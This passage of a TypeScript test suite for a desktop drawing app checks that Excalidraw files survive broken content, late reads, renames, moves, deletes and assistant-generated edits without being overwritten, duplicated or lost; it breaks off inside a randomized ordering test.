// MRK-185: a drawing is never replaced, duplicated or cut short. The real pane,
// tabs, folder store, frame and file queue run here. The doubles are the IPC,
// over a disk in memory, and the drawing page: a test calls `save` on the
// <z-frame> element, as the page does after each change.
import { createComponent, createMemo, createRoot, createSignal, flush, Show } from "solid-js";
import { render } from "@solidjs/web";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { FSEntry } from "@markdraw/core/types.ts";
import { createAppState, type AppState } from "./create-app-state.ts";
import { createPaneManager } from "./create-pane-manager.ts";
import { PaneView } from "../components/pane-view.tsx";
import { createFileLoader } from "../../../../apps/desktop/src/lib/file-loader.ts";
import { createFolder } from "../../../../apps/desktop/src/lib/folder.ts";
import { createTabActions } from "../../../../apps/desktop/src/lib/tab-actions.ts";
import { FileWatcher } from "../../../../apps/desktop/src/lib/watcher.ts";
import { createDrawingFiles, createDrawingGuard, drawingFiles, quitAfterSavingDrawings, withOpenDrawings } from "../../../../apps/desktop/src/components/drawing-files.ts";
import { createDrawingNotices } from "../../../../apps/desktop/src/components/drawing-notice.ts";
import { ExcalidrawFrame, type ExcalidrawFrameApi, type Scene } from "../../../../apps/desktop/src/components/excalidraw-frame.tsx";
import { createSecretVault } from "@markdraw/ai/secret-vault.ts";
import { setSecretFinder } from "../lib/held-address.ts";
import { writeGeneratedDrawing } from "../../../../apps/desktop/src/components/generate-drawing.ts";

vi.mock("../lib/dnd/index.ts", async (importOriginal) => ({
  ...await importOriginal<object>(),
  useDroppable: () => ({ ref: () => {}, isDropTarget: () => false }),
}));

interface Guest extends HTMLElement {
  drawingData?: { elements: { id: string }[] };
  save: (scene: Scene) => Promise<unknown>;
  getScene?: () => Promise<Scene>;
  applyMermaid?: () => Promise<unknown>;
}

const file = (path: string): FSEntry => ({ kind: "file", name: path.slice(path.lastIndexOf("/") + 1), path });
const one = file("one.excalidraw");
const two = file("two.excalidraw");
const scene = (...ids: string[]): Scene => ({ elements: ids.map((id) => ({ id })), appState: {}, files: {} });
const text = (...ids: string[]) => JSON.stringify(scene(...ids));
/** Ids of the shapes in a file, or null when there is no such file. */
const onDisk = (path: string): string[] | null => {
  const content = disk.get(path);
  return content === undefined ? null : (JSON.parse(content) as { elements: { id: string }[] }).elements.map(({ id }) => id);
};
const NOTICE = "Could not open this drawing. No change was made to the file. Reason: ";

let disk: Map<string, string>;
let unreadable: Map<string, string>;
/** Runs before a command touches the disk: a test can delay it or make it fail. */
let before: (command: string, path: string) => Promise<void> | void;
const invoke = vi.fn<(command: string, args: Record<string, string>) => Promise<unknown>>();
const disposers: (() => void)[] = [];
const writes = () => invoke.mock.calls.filter(([command]) => command === "write_file").map(([, args]) => args.path);

function moveOnDisk(from: string, to: string) {
  const moved = [...disk.keys()].filter((path) => path === from || path.startsWith(`${from}/`));
  if (moved.length === 0) throw new Error("No such file");
  for (const path of moved) {
    disk.set(to + path.slice(from.length), disk.get(path)!);
    disk.delete(path);
  }
}

beforeEach(() => {
  vi.useFakeTimers();
  localStorage.clear();
  vi.spyOn(console, "error").mockImplementation(() => {});
  disk = new Map([
    ["/a/one.excalidraw", text("one")], ["/a/two.excalidraw", text("two")],
    ["/a/sub/three.excalidraw", text("three")], ["/b/other.md", "other"],
  ]);
  unreadable = new Map();
  before = () => {};
  invoke.mockReset();
  invoke.mockImplementation(async (command, args) => {
    const path = args?.path ?? "";
    switch (command) {
      case "plugin:event|listen": return 1;
      case "read_dir": {
        const names = [...disk.keys()].filter((name) => name.startsWith(`${path}/`)).map((name) => name.slice(path.length + 1));
        const folders = new Set(names.filter((name) => name.includes("/")).map((name) => name.split("/")[0]!));
        return [
          ...[...folders].map((name): FSEntry => ({
            kind: "directory", name, path: name, children: names.filter((child) => child.startsWith(`${name}/`)).map(file),
          })),
          ...names.filter((name) => !name.includes("/")).map(file),
        ];
      }
      case "read_file": {
        await before(command, path);
        if (unreadable.has(path)) throw unreadable.get(path);
        if (!disk.has(path)) throw "No such file or directory (os error 2)";
        return disk.get(path);
      }
      case "write_file":
        await before(command, path);
        disk.set(path, args.content!);
        return;
      case "rename_file":
        await before(command, `${args.root}/${args.oldRelative}`);
        return moveOnDisk(`${args.root}/${args.oldRelative}`, `${args.root}/${args.newRelative}`);
      case "move_path":
        return moveOnDisk(`${args.srcRoot}/${args.srcRelative}`, `${args.dstRoot}/${args.dstRelative}`);
      case "trash_path":
        await before(command, `${args.root}/${args.relative}`);
        disk.delete(`${args.root}/${args.relative}`);
        return;
    }
  });
  vi.stubGlobal("__TAURI_INTERNALS__", { invoke, transformCallback: () => 1, convertFileSrc: (path: string) => path });
  vi.stubGlobal("__TAURI_EVENT_PLUGIN_INTERNALS__", { unregisterListener: vi.fn() });
});

afterEach(async () => {
  for (const dispose of disposers.splice(0)) dispose();
  before = () => {};
  // The file queue belongs to the window: let it empty before the next test.
  await vi.advanceTimersByTimeAsync(5_000);
  document.body.replaceChildren();
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
  vi.useRealTimers();
});

const pass = async (ms = 0) => {
  await vi.advanceTimersByTimeAsync(ms);
  flush();
};
/** Lets reads and renders finish, without reaching the write delay. */
const settle = async () => { for (let i = 0; i < 4; i += 1) await pass(5); };
/** Longer than the write delay and a retry. */
const written = () => pass(1_500);
/** A promise that a test opens by hand. */
function gate() {
  let open = () => {};
  const promise = new Promise<void>((resolve) => { open = resolve; });
  return { promise, open };
}

/** The desktop app around the drawings, with every pane on screen. */
async function app() {
  const apis = new Map<string, ExcalidrawFrameApi>();
  const saveErrors: string[][] = [];
  const parts = createRoot((dispose) => {
    disposers.push(dispose);
    const paneManager: ReturnType<typeof createPaneManager> = createPaneManager({
      onTabSelected: (pane, tab) => { void actions.selectTab(pane, tab); },
    });
    const state: AppState = createAppState({
      paneManager, getStoredTheme: () => "system", applyTheme: () => {},
      convertAdoc: async () => { throw new Error("unexpected"); },
      convertMarkdown: async () => ({ html: "", frontmatter: null, toc: null, meta: {} }),
    });
    const [rootPaths, setRootPaths] = createSignal(new Map<string, string>());
    const watcher = new FileWatcher(() => {});
    const loader = createFileLoader({ state, rootPaths, watcher });
    const actions: ReturnType<typeof createTabActions> = createTabActions({ state, rootPaths, ...loader });
    const folder = createFolder({
      state, rootPaths, setRootPaths, watcher, onRootClosed: actions.closeRootTabs, onFileRenamed: actions.renameOpenTab,
      confirmUnsavedRootClose: async () => "cancel",
    });
    return { paneManager, state, rootPaths, actions, folder, drawings: withOpenDrawings({ rootPaths, folder }) };
  });
  const { paneManager, state, rootPaths, actions } = parts;
  const renderExcalidraw = (entry: FSEntry, rootId: string) => {
    const path = createMemo(() => `${rootPaths().get(rootId)}/${entry.path}`);
    return createComponent(Show, {
      get when() { return path(); },
      get children() {
        return createComponent(ExcalidrawFrame, {
          get filePath() { return path(); },
          onFrameApi: (key, api) => { if (api) apis.set(key, api); else apis.delete(key); },
          onSaveError: (...error) => { saveErrors.push(error); },
        });
      },
    } as never);
  };
  const show = (paneIndex: number) => {
    const host = document.body.appendChild(document.createElement("div"));
    disposers.push(render(() => createComponent(PaneView, {
      pane: paneManager.panes()[paneIndex]!, state, paneIndex, isActive: paneIndex === 0, renderExcalidraw,
    }), host));
    return {
      guest: () => host.querySelector("z-frame") as unknown as Guest | null,
      shapes: () => (host.querySelector("z-frame") as unknown as Guest | null)?.drawingData?.elements.map(({ id }) => id),
      message: () => host.querySelector(".media-stage .media-message")?.textContent ?? null,
    };
  };
  const open = async (entry: FSEntry) => {
    void actions.openFile(entry, "/a", true);
    await settle();
  };
  await parts.folder.openFolderPath("/b");
  await parts.folder.openFolderPath("/a");
  await settle();
  return { ...parts, apis, saveErrors, open, show, pane: show(0) };
}

/** Every way the app has to write an open drawing, one after the other. The
 *  element drops `save` when it leaves the screen, so the caller keeps it: a
 *  report of the page may already be on its way then. */
async function tryEveryWrite(t: Awaited<ReturnType<typeof app>>, save: Guest["save"], path: string) {
  await save(scene("intruder"));
  await written();
  expect(await t.apis.get(path)!.applyMermaid({ mermaid: "graph TD", mode: "append" })).toMatchObject({ ok: false });
  for (const mode of ["append", "replace-all"] as const) {
    const [root, rel] = ["/a", path.slice(3)];
    expect(await writeGeneratedDrawing({ absPath: path, rel, root }, { elements: [{ id: "generated" }] }, mode, {
      readFileByPath: async () => (unreadable.has(path) ? null : disk.get(path) ?? null),
      createFile: async () => { throw "file already exists"; },
      writeFile: async (to, content) => { await invoke("write_file", { path: to, content }); },
    })).toMatchObject({ ok: false });
  }
  await save(scene("intruder"));
  await t.open(two);
  await written();
  const exit = vi.fn(async () => {});
  void quitAfterSavingDrawings(exit);
  await pass(2_500);
  expect(exit).toHaveBeenCalledTimes(1);
}

describe("a file that cannot be opened as a drawing", () => {
  const broken: Record<string, string> = {
    "text that is not JSON": "{ not a drawing",
    "a drawing cut in the middle": text("one").slice(0, 20),
    "a list": "[]",
    "null": "null",
    "the JSON of something else": '{"name":"markdraw"}',
    "shapes that are not a list": '{"type":"excalidraw","elements":"none"}',
    "a list with something that is not a shape": '{"elements":[1]}',
    "settings that are not an object": '{"elements":[],"appState":"x"}',
    "settings in a list": '{"elements":[],"appState":["x"]}',
    "pictures that are not an object": '{"elements":[],"files":"x"}',
    "pictures in a list": '{"elements":[],"files":["x"]}',
    "no shapes and no type": '{"elements":null}',
    "a list of nulls": '{"type":"excalidraw","elements":[null]}',
    "a shape beside something that is not one": '{"elements":[{"id":"one"},null,1]}',
    "a byte order mark before text that is not JSON": "\uFEFF{ not a drawing",
    "a byte order mark in the middle": '{"elements":\uFEFF[]}',
  };
  for (const [what, content] of Object.entries(broken)) {
    it(`shows the notice and is never written: ${what}`, async () => {
      disk.set("/a/one.excalidraw", content);
      const release = gate();
      before = (command) => (command === "read_file" ? release.promise : undefined);
      const t = await app();
      await t.open(one);
      const { save } = t.pane.guest()!;
      // A change that arrives while the file is still being read.
      await save(scene("early"));
      release.open();
      await settle();
      expect(t.pane.message()!.startsWith(NOTICE)).toBe(true);
      expect(t.pane.message()!.length).toBeGreaterThan(NOTICE.length);
      expect(t.pane.guest()).toBeNull();
      await tryEveryWrite(t, save, "/a/one.excalidraw");
      expect(disk.get("/a/one.excalidraw")).toBe(content);
      expect(writes()).toEqual([]);
    });
  }

  it("shows why the file could not be read, and opens it again once it can", async () => {
    unreadable.set("/a/one.excalidraw", "Permission denied (os error 13)");
    const t = await app();
    await t.open(one);
    expect(t.pane.message()).toBe(`${NOTICE}Permission denied (os error 13)`);
    expect(t.apis.get("/a/one.excalidraw")!.problem()).toBe("Permission denied (os error 13)");
    await t.open(two);
    expect([t.pane.message(), t.pane.shapes()]).toEqual([null, ["two"]]);
    await t.pane.guest()!.save(scene("two", "drawn"));
    unreadable.clear();
    await t.open(one);
    expect([t.pane.message(), t.pane.shapes()]).toEqual([null, ["one"]]);
    await t.pane.guest()!.save(scene("one", "drawn"));
    await written();
    expect([onDisk("/a/one.excalidraw"), onDisk("/a/two.excalidraw")]).toEqual([["one", "drawn"], ["two", "drawn"]]);
  });

  for (const [what, content] of [["0 bytes", ""], ["only spaces", " \n\t "]] as const) {
    it(`an empty file is a blank drawing that can be edited: ${what}`, async () => {
      disk.set("/a/one.excalidraw", content);
      const t = await app();
      await t.open(one);
      expect([t.pane.message(), t.pane.shapes()]).toEqual([null, []]);
      expect(writes()).toEqual([]);
      await t.pane.guest()!.save(scene("first"));
      await written();
      expect(onDisk("/a/one.excalidraw")).toEqual(["first"]);
    });
  }

  it("a drawing of Excalidraw with no list of shapes opens blank", async () => {
    disk.set("/a/one.excalidraw", '{"type":"excalidraw","version":2}');
    const t = await app();
    await t.open(one);
    expect([t.pane.message(), t.pane.shapes()]).toEqual([null, []]);
  });
});

describe("a drawing with fields left empty opens and can be edited", () => {
  const harmless: Record<string, [string, string[]]> = {
    "the list of shapes is null": ['{"type":"excalidraw","elements":null}', []],
    "the settings are null": ['{"elements":[{"id":"one"}],"appState":null}', ["one"]],
    "the settings are an empty list": ['{"elements":[{"id":"one"}],"appState":[]}', ["one"]],
    "the pictures are null": ['{"elements":[{"id":"one"}],"files":null}', ["one"]],
    "the pictures are an empty list": ['{"elements":[{"id":"one"}],"files":[]}', ["one"]],
    "a null between the shapes": ['{"elements":[null,{"id":"one"},null,{"id":"b"}]}', ["one", "b"]],
    "a byte order mark": ['\uFEFF{"type":"excalidraw","elements":[{"id":"one"}]}', ["one"]],
  };
  for (const [what, [content, shapes]] of Object.entries(harmless)) {
    it(what, async () => {
      disk.set("/a/one.excalidraw", content);
      const t = await app();
      await t.open(one);
      expect([t.pane.message(), t.pane.shapes()]).toEqual([null, shapes]);
      expect(t.pane.guest()!.drawingData).toMatchObject({ appState: {}, files: {} });
      await written();
      // Opening alone does not touch the file.
      expect([disk.get("/a/one.excalidraw"), writes()]).toEqual([content, []]);
      await t.pane.guest()!.save(scene(...shapes, "drawn"));
      await written();
      expect(onDisk("/a/one.excalidraw")).toEqual([...shapes, "drawn"]);
    });
  }
});

describe("a read that ends late", () => {
  /** One frame whose path and reload token the test changes. */
  function frame() {
    const [path, setPath] = createSignal("/a/one.excalidraw");
    const [token, setToken] = createSignal(0);
    const [suppressed, setSuppressed] = createSignal(false);
    const host = document.body.appendChild(document.createElement("div"));
    const apis = new Map<string, ExcalidrawFrameApi | null>();
    const dispose = render(() => createComponent(ExcalidrawFrame, {
      get filePath() { return path(); },
      get reloadToken() { return token(); },
      get suppressSave() { return suppressed(); },
      onFrameApi: (key, api) => { apis.set(key, api); },
    }), host);
    disposers.push(dispose);
    const guest = () => host.querySelector("z-frame") as unknown as Guest;
    return { apis, dispose, guest, message: () => host.querySelector(".media-message")?.textContent ?? null, setPath, setSuppressed, setToken, shapes: () => guest().drawingData?.elements.map(({ id }) => id) };
  }

  it("does not reach the drawing that took its place", async () => {
    const late = gate();
    before = (command, path) => (command === "read_file" && path === "/a/one.excalidraw" ? late.promise : undefined);
    const t = frame();
    await settle();
    const { save } = t.guest();
    t.setPath("/a/two.excalidraw");
    await settle();
    expect(t.shapes()).toEqual(["two"]);
    late.open();
    await settle();
    expect(t.shapes()).toEqual(["two"]);
    // The page of the first drawing still had a change to report.
    await save(scene("one", "late"));
    await written();
    expect([onDisk("/a/one.excalidraw"), onDisk("/a/two.excalidraw")]).toEqual([["one"], ["two"]]);
  });

  it("does not replace what a newer read of the same file brought", async () => {
    const late = gate();
    let reads = 0;
    before = (command) => (command === "read_file" && ++reads === 1 ? late.promise.then(() => { throw "too late"; }) : undefined);
    const t = frame();
    await settle();
    t.setToken(1);
    await settle();
    expect(t.shapes()).toEqual(["one"]);
    late.open();
    await settle();
    expect(t.shapes()).toEqual(["one"]);
  });

  it("does nothing after the pane was closed", async () => {
    const late = gate();
    before = (command) => (command === "read_file" ? late.promise : undefined);
    const t = frame();
    await settle();
    const guest = t.guest();
    const { save } = guest;
    t.dispose();
    late.open();
    await settle();
    expect(guest.drawingData).toBeUndefined();
    await save(scene("late"));
    await written();
    expect(writes()).toEqual([]);
  });

  it("the assistant cannot draw before the file was read", async () => {
    const late = gate();
    before = (command) => (command === "read_file" ? late.promise : undefined);
    const t = frame();
    await settle();
    const draw = vi.fn(async () => ({ ok: true }));
    Object.assign(t.guest(), { getScene: async () => scene("blank"), applyMermaid: draw });
    const api = t.apis.get("/a/one.excalidraw")!;
    expect(await api.getScene()).toBeNull();
    expect(await api.applyMermaid({ mermaid: "graph TD", mode: "append" })).toMatchObject({ ok: false });
    expect(draw).not.toHaveBeenCalled();
    late.open();
    await settle();
    expect(await api.getScene()).toEqual(scene("blank"));
    expect(await api.applyMermaid({ mermaid: "graph TD", mode: "append" })).toEqual({ ok: true });
  });

  it("a change of the page during a reload is not written over what is being read", async () => {
    const t = frame();
    await settle();
    const late = gate();
    before = (command) => (command === "read_file" ? late.promise : undefined);
    disk.set("/a/one.excalidraw", text("from the host"));
    t.setToken(1);
    await settle();
    await t.guest().save(scene("one", "older"));
    await written();
    expect(writes()).toEqual([]);
    late.open();
    await settle();
    await written();
    expect([t.shapes(), onDisk("/a/one.excalidraw")]).toEqual([["from the host"], ["from the host"]]);
  });

  it("a reload that works takes the notice away, and only the new canvas answers", async () => {
    const t = frame();
    await settle();
    const first = t.guest();
    Object.assign(first, { getScene: async () => scene("the canvas that is gone") });
    disk.set("/a/one.excalidraw", "{ not a drawing");
    t.setToken(1);
    await settle();
    const api = t.apis.get("/a/one.excalidraw")!;
    expect(t.message()!.startsWith(NOTICE)).toBe(true);
    expect(await api.getScene()).toBeNull();
    disk.set("/a/one.excalidraw", text("repaired"));
    t.setToken(2);
    // Asked at every step of the reload: the old canvas never answers for the new one.
    const answers: Promise<unknown>[] = [];
    const ask = () => {
      answers.push(api.getScene());
      if (answers.length < 400) queueMicrotask(ask);
    };
    ask();
    await settle();
    expect(answers.length).toBe(400);
    expect((await Promise.all(answers)).filter((answer) => answer !== null)).toEqual([]);
    expect([t.message(), api.problem(), t.shapes()]).toEqual([null, null, ["repaired"]]);
    expect(t.guest()).not.toBe(first);
    await t.guest().save(scene("repaired", "drawn"));
    await written();
    expect(onDisk("/a/one.excalidraw")).toEqual(["repaired", "drawn"]);
  });

  it("a write that failed once is not tried again after the host took the file over", async () => {
    before = (command) => { if (command === "write_file") throw "locked"; };
    const t = frame();
    await settle();
    await t.guest().save(scene("one", "older"));
    await pass(450);
    expect(writes().length).toBe(1);
    t.setSuppressed(true);
    await settle();
    before = () => {};
    await written();
    expect([writes().length, onDisk("/a/one.excalidraw")]).toEqual([1, ["one"]]);
  });

  it("a change made after a failed write is not written while the host has the file, and is kept for the close", async () => {
    let locked = true;
    before = (command) => { if (command === "write_file" && locked) throw "locked"; };
    const t = frame();
    await settle();
    await t.guest().save(scene("one", "refused"));
    await written();
    locked = false;
    await t.guest().save(scene("one", "refused", "more"));
    t.setSuppressed(true);
    await settle();
    await written();
    expect(onDisk("/a/one.excalidraw")).toEqual(["one"]);
    t.dispose();
    await written();
    expect(onDisk("/a/one.excalidraw")).toEqual(["one", "refused", "more"]);
  });

  it("the reload after the assistant wrote shows the new content and drops the older change", async () => {
    const t = frame();
    await settle();
    await t.guest().save(scene("one", "older"));
    t.setSuppressed(true);
    await settle();
    await t.guest().save(scene("one", "while the assistant writes"));
    disk.set("/a/one.excalidraw", text("generated"));
    t.setToken(1);
    await settle();
    expect(t.shapes()).toEqual(["generated"]);
    t.setSuppressed(false);
    await written();
    expect([onDisk("/a/one.excalidraw"), writes()]).toEqual([["generated"], []]);
    await t.guest().save(scene("generated", "drawn"));
    await written();
    expect(onDisk("/a/one.excalidraw")).toEqual(["generated", "drawn"]);
  });
});

describe("rename, move and delete of an open drawing", () => {
  const OLD = "/a/one.excalidraw";
  const NEW = "/a/new.excalidraw";
  const operations = {
    "a rename": { from: OLD, to: NEW, entry: one, run: (t: Awaited<ReturnType<typeof app>>) => t.drawings.rename(one, "/a", "new.excalidraw") },
    "a move to a folder": { from: OLD, to: "/a/sub/one.excalidraw", entry: one, run: (t: Awaited<ReturnType<typeof app>>) => t.drawings.move(one, "sub", "/a") },
    "a move to another workspace": { from: OLD, to: "/b/one.excalidraw", entry: one, run: (t: Awaited<ReturnType<typeof app>>) => t.drawings.move(one, "", "/a", "/b") },
    "the rename of its folder": {
      from: "/a/sub/three.excalidraw", to: "/a/dir/three.excalidraw", entry: file("sub/three.excalidraw"),
      run: (t: Awaited<ReturnType<typeof app>>) => t.drawings.rename({ kind: "directory", name: "sub", path: "sub", children: [] }, "/a", "dir"),
    },
  };
  for (const [name, { from, to, entry, run }] of Object.entries(operations)) {
    it(`${name} right after a change leaves one file, with the change`, async () => {
      const t = await app();
      await t.open(entry);
      await t.pane.guest()!.save(scene("saved"));
      await written();
      await t.pane.guest()!.save(scene("saved", "last"));
      void run(t);
      await settle();
      await written();
      expect([onDisk(from), onDisk(to)]).toEqual([null, ["saved", "last"]]);
      expect(t.pane.shapes()).toEqual(["saved", "last"]);
      await t.pane.guest()!.save(scene("saved", "last", "after"));
      await written();
      expect([onDisk(from), onDisk(to)]).toEqual([null, ["saved", "last", "after"]]);
    });
  }

  /** The app waits for the last stroke, then asks the backend for the rename. */
  const renameAsked = async () => {
    await pass(200);
    expect(invoke.mock.calls.filter(([command]) => command === "rename_file")).toHaveLength(1);
  };
  /** The page of the drawing reports a change 80 ms after it, and only while it
   *  is on screen: a page that was removed runs no timer. */
  const strokeInPage = (guest: Guest, change: Scene) => {
    setTimeout(() => { if (guest.isConnected) void guest.save(change); }, 80);
  };
  for (const [name, { from, to, entry, run }] of Object.entries(operations)) {
    it(`${name} before the page reported the last stroke takes it to the new place`, async () => {
      const t = await app();
      await t.open(entry);
      strokeInPage(t.pane.guest()!, scene("base", "stroke"));
      void run(t);
      await written();
      await settle();
      expect([onDisk(from), onDisk(to)]).toEqual([null, ["base", "stroke"]]);
      expect(t.pane.shapes()).toEqual(["base", "stroke"]);
    });
  }

  it("a delete before the page reported the last stroke brings nothing back", async () => {
    const t = await app();
    await t.open(one);
    strokeInPage(t.pane.guest()!, scene("one", "stroke"));
    void t.drawings.delete(one, "/a");
    await written();
    expect([onDisk(OLD), writes()]).toEqual([null, []]);
  });

  it("a rename that changes only the case takes the last change, and the other open drawing keeps its own", async () => {
    const t = await app();
    t.paneManager.splitFromActive();
    await settle();
    const other = t.show(1);
    await t.open(two);
    await other.guest()!.save(scene("two", "mine"));
    t.paneManager.setActivePane(0);
    await settle();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "last"));
    void t.drawings.rename(one, "/a", "One.excalidraw");
    await written();
    expect([onDisk(OLD), onDisk("/a/One.excalidraw"), onDisk("/a/two.excalidraw")])
      .toEqual([null, ["one", "last"], ["two", "mine"]]);
  });

  it("a drawing already saved does not bring the old name back", async () => {
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("saved"));
    await written();
    void t.drawings.rename(one, "/a", "new.excalidraw");
    await settle();
    await written();
    expect([onDisk(OLD), onDisk(NEW)]).toEqual([null, ["saved"]]);
  });

  it("a change made while the file is being renamed goes to the new name and stays on screen", async () => {
    const renaming = gate();
    before = (command) => (command === "rename_file" ? renaming.promise : undefined);
    const t = await app();
    await t.open(one);
    void t.drawings.rename(one, "/a", "new.excalidraw");
    await renameAsked();
    await t.pane.guest()!.save(scene("one", "during"));
    await written();
    expect(writes()).toEqual([]);
    renaming.open();
    await settle();
    await written();
    expect([onDisk(OLD), onDisk(NEW), t.pane.shapes()]).toEqual([null, ["one", "during"], ["one", "during"]]);
  });

  it("a write that is running ends before the file is renamed", async () => {
    const writing = gate();
    before = (command) => (command === "write_file" ? writing.promise : undefined);
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "slow"));
    await pass(450);
    void t.drawings.rename(one, "/a", "new.excalidraw");
    await written();
    expect([onDisk(OLD), onDisk(NEW)]).toEqual([["one"], null]);
    writing.open();
    await settle();
    await written();
    expect([onDisk(OLD), onDisk(NEW)]).toEqual([null, ["one", "slow"]]);
  });

  it("a rename that fails keeps the drawing and its changes under the old name", async () => {
    const renaming = gate();
    before = (command) => (command === "rename_file" ? renaming.promise.then(() => { throw "destination already exists"; }) : undefined);
    const t = await app();
    await t.open(one);
    const result = t.drawings.rename(one, "/a", "two.excalidraw").catch((error: unknown) => error);
    await renameAsked();
    await t.pane.guest()!.save(scene("one", "during"));
    renaming.open();
    expect(await result).toBe("destination already exists");
    await written();
    expect([onDisk(OLD), onDisk("/a/two.excalidraw")]).toEqual([["one", "during"], ["two"]]);
    await t.pane.guest()!.save(scene("one", "after"));
    await written();
    expect(onDisk(OLD)).toEqual(["one", "after"]);
  });

  it("a change that could not be written goes to the new name", async () => {
    let locked = true;
    before = (command) => { if (command === "write_file" && locked) throw "locked"; };
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "kept"));
    await written();
    locked = false;
    // Only the queue: the pane would write it again when its canvas closes.
    await drawingFiles.relocate(OLD, NEW, async () => { moveOnDisk(OLD, NEW); });
    await settle();
    expect([onDisk(OLD), onDisk(NEW)]).toEqual([null, ["one", "kept"]]);
  });

  it("two renames in a row leave only the last name", async () => {
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(scene("one", "last"));
    void t.drawings.rename(one, "/a", "new.excalidraw");
    void t.drawings.rename(file("new.excalidraw"), "/a", "newest.excalidraw");
    await settle();
    await written();
    expect([onDisk(OLD), onDisk(NEW), onDisk("/a/newest.excalidraw")]).toEqual([null, null, ["one", "last"]]);
  });

  it("a canvas that is still on screen after the rename writes to the new name", async () => {
    const host = document.body.appendChild(document.createElement("div"));
    disposers.push(render(() => createComponent(ExcalidrawFrame, { filePath: OLD }), host));
    await settle();
    const { save } = host.querySelector("z-frame") as unknown as Guest;
    // The file is renamed, and no pane has taken the new name yet.
    const { rename } = withOpenDrawings({
      rootPaths: () => new Map([["/a", "/a"]]),
      folder: { handleRename: async () => moveOnDisk(OLD, NEW), handleMove: async () => {}, handleDelete: async () => {} },
    });
    await rename(one, "/a", "new.excalidraw");
    await save(scene("one", "after"));
    await written();
    expect([onDisk(OLD), onDisk(NEW)]).toEqual([null, ["one", "after"]]);
  });

  it("a rename reaches the drawing shown in the other pane", async () => {
    const t = await app();
    t.paneManager.splitFromActive();
    await settle();
    const other = t.show(1);
    await t.open(one);
    await other.guest()!.save(scene("one", "last"));
    t.paneManager.setActivePane(0);
    await settle();
    void t.drawings.rename(one, "/a", "new.excalidraw");
    await settle();
    await other.guest()!.save(scene("one", "last", "after"));
    await written();
    expect([onDisk(OLD), onDisk(NEW)]).toEqual([null, ["one", "last", "after"]]);
  });

  it("a deleted drawing does not come back, with a change before, during and after", async () => {
    const deleting = gate();
    const t = await app();
    await t.open(one);
    const { save } = t.pane.guest()!;
    await save(scene("one", "before"));
    before = (command) => (command === "trash_path" ? deleting.promise : undefined);
    void t.drawings.delete(one, "/a");
    await settle();
    await save(scene("one", "during"));
    await written();
    deleting.open();
    await settle();
    await save(scene("one", "after"));
    await written();
    expect(onDisk(OLD)).toBeNull();
  });

  it("a deleted drawing does not come back from the other pane, and the same name can be used again", async () => {
    const t = await app();
    t.paneManager.splitFromActive();
    await settle();
    const other = t.show(1);
    await t.open(one);
    t.paneManager.setActivePane(0);
    await settle();
    void t.drawings.delete(one, "/a");
    await settle();
    await other.guest()!.save(scene("ghost"));
    await written();
    expect(onDisk(OLD)).toBeNull();
    disk.set(OLD, "");
    await t.open(one);
    await t.pane.guest()!.save(scene("new"));
    await written();
    expect(onDisk(OLD)).toEqual(["new"]);
  });

  it("a delete that fails keeps the change made meanwhile", async () => {
    const deleting = gate();
    before = (command) => (command === "trash_path" ? deleting.promise.then(() => { throw "no trash"; }) : undefined);
    const t = await app();
    await t.open(one);
    const result = t.drawings.delete(one, "/a").catch((error: unknown) => error);
    await settle();
    await t.pane.guest()!.save(scene("one", "during"));
    deleting.open();
    expect(await result).toBe("no trash");
    await written();
    expect(onDisk(OLD)).toEqual(["one", "during"]);
  });
});

// Two canvases show the file while it is renamed, and one of them still has the
// old name: the same file open through two nested workspaces.
describe("changes under both names of a file that is being renamed", () => {
  /** Renames /OLD to /NEW. `during` runs between the rename and its end. */
  async function renaming(during: (old: (text: string) => void, fresh: (text: string) => void, save: (path: string) => void) => Promise<void> | void) {
    const files = new Map([["/OLD", "saved"]]);
    const log: string[] = [];
    const queue = createDrawingFiles({
      read: async (path) => files.get(path)!,
      write: async (path, content) => { log.push(path); files.set(path, content); },
    });
    const old = queue.open("/OLD", () => {});
    void queue.relocate("/OLD", "/NEW", async () => {
      files.set("/NEW", files.get("/OLD")!);
      files.delete("/OLD");
      const fresh = queue.open("/NEW", () => {});
      await during(old.change, fresh.change, (path) => void queue.saveFile(path));
    });
    await written();
    await written();
    return { files: [...files], log };
  }

  for (const [when, wait] of [["at once", 5], ["after the write delay", 450]] as const) {
    it(`the newer one stays, ${when}: under the new name`, async () => {
      const { files } = await renaming(async (old, fresh) => {
        old("older");
        await new Promise((resolve) => setTimeout(resolve, wait));
        fresh("newer");
        await new Promise((resolve) => setTimeout(resolve, wait));
      });
      expect(files).toEqual([["/NEW", "newer"]]);
    });

    it(`the newer one stays, ${when}: under the old name`, async () => {
      const { files } = await renaming(async (old, fresh) => {
        fresh("older");
        await new Promise((resolve) => setTimeout(resolve, wait));
        old("newer");
        await new Promise((resolve) => setTimeout(resolve, wait));
      });
      expect(files).toEqual([["/NEW", "newer"]]);
    });
  }

  it("a change made just before the rename ends is written, once", async () => {
    expect(await renaming((old) => old("last"))).toEqual({ files: [["/NEW", "last"]], log: ["/NEW"] });
  });

  it("Save during the rename does not bring the old name back", async () => {
    const result = await renaming(async (old, _fresh, save) => {
      old("last");
      save("/OLD");
      await new Promise((resolve) => setTimeout(resolve, 5));
    });
    expect(result).toEqual({ files: [["/NEW", "last"]], log: ["/NEW"] });
  });

  it("holds in random orders of changes, renames, closes, Save and locked files", async () => {
    // Its own clock: the fake timers are much slower for this many steps.
    let now = 0;
    let ids = 0;
    let timers: { id: number; at: number; run: () => void }[] = [];
    vi.stubGlobal("setTimeout", (run: () => void, ms = 0) => { timers.push({ id: ++ids, at: now + ms, run }); return ids; });
    vi.stubGlobal("clearTimeout", (id: number) => { timers = timers.filter((timer) => timer.id !== id); });
    const microtasks = async () => { for (let i = 0; i < 30; i += 1) await Promise.resolve(); };
    const advance = async (ms: number) => {
      const end = now + ms;
      await microtasks();
      for (;;) {
        timers.sort((a, b) => a.at - b.at || a.id - b.id);
        if (!timers[0] || timers[0].at > end) break;
        const timer = timers.shift()!;
        now = timer.at;
        timer.run();
        await microtasks();
      }
      now = end;
    };
    const sleep = (ms: number) => new Promise<void>((resolve) => { setTimeout(resolve, ms); });

    async function run(seed: number) {
      let state = seed;
